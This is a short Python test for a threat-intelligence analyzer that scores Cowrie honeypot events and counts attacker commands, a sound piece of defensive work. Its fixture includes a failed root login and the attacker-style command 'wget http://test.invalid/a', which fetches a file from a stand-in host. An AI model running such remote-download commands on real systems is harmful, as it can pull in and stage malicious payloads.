
from cti.analyzer import analyze_events

def test_risk_score_and_profile():
    events = [
        {"src_ip":"203.0.113.5","eventid":"cowrie.login.failed","username":"root","password":"bad"},
        {"src_ip":"203.0.113.5","eventid":"cowrie.command.input","input":"wget http://test.invalid/a"},
    ]
    result = analyze_events(events)
    assert len(result) == 1
    assert result[0]["src_ip"] == "203.0.113.5"
    assert result[0]["risk_score"] > 0
    assert result[0]["commands"] == 1
